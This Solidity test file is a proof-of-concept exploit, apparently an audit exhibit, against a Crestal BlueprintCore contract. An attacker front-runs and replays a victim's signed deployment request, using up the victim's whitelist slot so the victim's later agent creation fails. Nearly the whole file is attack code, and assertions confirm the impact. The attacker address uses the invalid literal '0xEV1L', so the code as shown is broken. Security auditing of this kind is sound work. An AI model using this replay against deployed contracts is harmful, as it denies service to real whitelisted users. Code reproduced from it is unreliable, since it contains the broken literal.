// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L05_r1 is ExhibitHarness {
    address victim = vm.addr(0xB0B);
    address attacker = vm.addr(0xEV1L);

    function _setup() internal {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);
        // admin whitelists the victim (normal protocol setup)
        blueprint.addWhitelistAddress(victim);
    }

    function _victimSig(bytes32 pid) internal view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, "prop", "https://app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xB0B, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid1 = keccak256("victim project 1");
        bytes32 pid2 = keccak256("victim project 2");

        // PROBE BEFORE: victim's own fresh whitelist agent creation succeeds
        vm.startPrank(victim);
        (bool okB,) = address(blueprint).call(
            abi.encodeCall(
                BlueprintCore.createAgentWithWhitelistUsers,
                (pid1, "prop", dummyAddress, "https://app.crestal.network", 0)
            )
        );
        vm.stopPrank();
        _probe("victimCreateAgent", address(blueprint),
            abi.encodeCall(BlueprintCore.createAgentWithWhitelistUsers, (pid2, "prop", dummyAddress, "https://app.crestal.network", 0)));
        assertTrue(okB, "probe before failed");

        // victim signs intent for a second agent on a new project
        bytes32 pid3 = keccak256("victim project 3");
        bytes memory sig = _victimSig(pid3);

        // ATTACK: attacker front-runs and replays the victim's signature
        vm.startPrank(attacker);
        (bool okA,) = address(blueprint).call(
            abi.encodeCall(
                BlueprintCore.createAgentWithWhitelistUsersWithSig,
                (pid3, "prop", dummyAddress, "https://app.crestal.network", 0, sig)
            )
        );
        vm.stopPrank();
        assertTrue(okA, "replay submission failed");

        // whitelist slot of the victim was consumed by the attacker's replay
        assertTrue(
            blueprint.whitelistUsers(victim) == BlueprintCore.Status.Pickup,
            "victim whitelist slot not consumed"
        );

        // PROBE AFTER: a FRESH agent creation by the victim now reverts
        bytes32 pid4 = keccak256("victim project 4");
        vm.startPrank(victim);
        (bool okAfter,) = address(blueprint).call(
            abi.encodeCall(
                BlueprintCore.createAgentWithWhitelistUsers,
                (pid4, "prop", dummyAddress, "https://app.crestal.network", 0)
            )
        );
        vm.stopPrank();
        _probe("victimCreateAgent", address(blueprint),
            abi.encodeCall(BlueprintCore.createAgentWithWhitelistUsers, (pid4, "prop", dummyAddress, "https://app.crestal.network", 0)));
        assertFalse(okAfter, "victim could still create agent after replay");
    }
}
